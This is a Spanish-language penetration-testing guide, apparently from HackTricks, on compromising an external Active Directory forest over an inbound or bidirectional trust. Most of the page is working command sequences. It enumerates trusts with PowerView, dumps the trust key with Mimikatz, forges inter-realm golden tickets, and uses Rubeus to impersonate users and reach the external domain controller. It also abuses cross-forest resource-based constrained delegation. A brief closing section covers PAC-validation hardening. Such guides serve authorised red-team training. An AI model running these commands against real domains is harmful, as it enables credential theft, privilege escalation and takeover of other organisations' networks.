# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Dominio de bosque externo: unidireccional (entrante) o bidireccional

{{#include ../../banners/hacktricks-training.md}}

En este escenario, un dominio externo confía en ti (o ambos confían entre sí), así que puedes obtener algún tipo de acceso a él.

## <span class="translation-source-anchor" id="enumeration"></span>Enumeración

En primer lugar, debes **enumerar** la **relación de confianza**:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` te permiten ver rápidamente si es probable que funcionen las vías de abuso entre bosques (RBCD, SIDHistory) sin requisitos previos adicionales.<sup>[[2]](#references)</sup>

En la enumeración anterior se encontró que el usuario **`crossuser`** pertenece al grupo **`External Admins`** , que tiene **acceso de administrador** en el **DC del dominio externo**.

## <span class="translation-source-anchor" id="initial-access"></span>Acceso inicial

Si **no** encuentras ningún acceso **especial** de tu usuario en el otro dominio, aún puedes volver a la metodología de AD e intentar **escalar privilegios desde un usuario sin privilegios** (por ejemplo, técnicas como Kerberoasting):

Puedes usar **las funciones de Powerview** para **enumerar** el **otro dominio** usando el parámetro `-Domain`, como en:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Suplantación

### <span class="translation-source-anchor" id="logging-in"></span>Inicio de sesión

Usando un método habitual con las credenciales de los usuarios que tienen acceso al dominio externo, deberías poder acceder a:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Abuso del historial de SID

También podrías abusar del [**historial de SID**](sid-history-injection.md) en una relación de confianza entre bosques.

Si un usuario se migra **de un bosque a otro** y **el filtrado de SID no está habilitado**, es posible **agregar un SID del otro bosque**, y este **SID** se **agregará** al **token del usuario** al autenticarse **a través de la relación de confianza**.

> [!WARNING]
> Como recordatorio, puedes obtener la clave de firma con
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Podrías **firmar con** la clave **de confianza** un **TGT que suplante** al usuario del dominio actual.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Procedimiento completo para suplantar al usuario

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD entre bosques cuando controlas una cuenta de máquina en el bosque que confía (sin filtrado de SID ni autenticación selectiva)

Si tu principal extranjero (FSP) pertenece a un grupo que puede escribir objetos de equipo en el bosque que confía (por ejemplo, `Account Operators` o un grupo personalizado de aprovisionamiento), puedes configurar la **delegación restringida basada en recursos** en un host de destino de ese bosque y suplantar a cualquier usuario de allí:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Esto solo funciona cuando **SelectiveAuthentication está deshabilitada** y el **filtrado de SID** no elimina el SID que controlas. Es una vía rápida de movimiento lateral que evita falsificar SIDHistory y que a menudo se pasa por alto al revisar las relaciones de confianza.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Refuerzo de la validación de PAC

Las actualizaciones de validación de firmas PAC para **CVE-2024-26248**/**CVE-2024-29056** imponen la firma en los tickets entre bosques. En **modo de compatibilidad**, las rutas PAC/SIDHistory/S4U falsificadas entre reinos aún pueden funcionar en controladores de dominio sin parchear. En **modo de cumplimiento**, se rechazan los datos PAC sin firmar o manipulados que atraviesan una confianza entre bosques, a menos que también se tenga la clave de confianza del bosque de destino. Las anulaciones del registro (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) pueden debilitar esta protección mientras sigan estando disponibles.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Microsoft KB5037754: cambios en la validación de PAC para CVE-2024-26248 y CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [Especificación MS-PAC: detalles sobre el filtrado de SID y la transformación de notificaciones](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
